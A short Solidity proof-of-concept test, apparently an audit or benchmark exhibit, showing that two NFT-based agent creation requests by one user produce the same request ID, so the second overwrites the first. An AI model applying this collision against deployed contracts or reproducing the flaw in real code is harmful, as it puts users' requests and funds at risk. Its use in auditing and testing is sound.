// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L05_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("cond_victim_mistake", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address user = address(0xB0B);
        nft.mint(user, 1);
        nft.mint(user, 2);

        (bytes32 r1, bytes32 r2) = _twoNftRequests(user);
        assertEq(r1, r2, "second NFT request did not overwrite first requestID");
    }

    function _twoNftRequests(address user) private returns (bytes32 r1, bytes32 r2) {
        vm.startPrank(user);
        r1 = blueprint.createAgentWithNFT(bytes32(0), "proposal", address(0), "url1", 1);
        r2 = blueprint.createAgentWithNFT(bytes32(0), "proposal", address(0), "url2", 2);
        vm.stopPrank();
    }
}
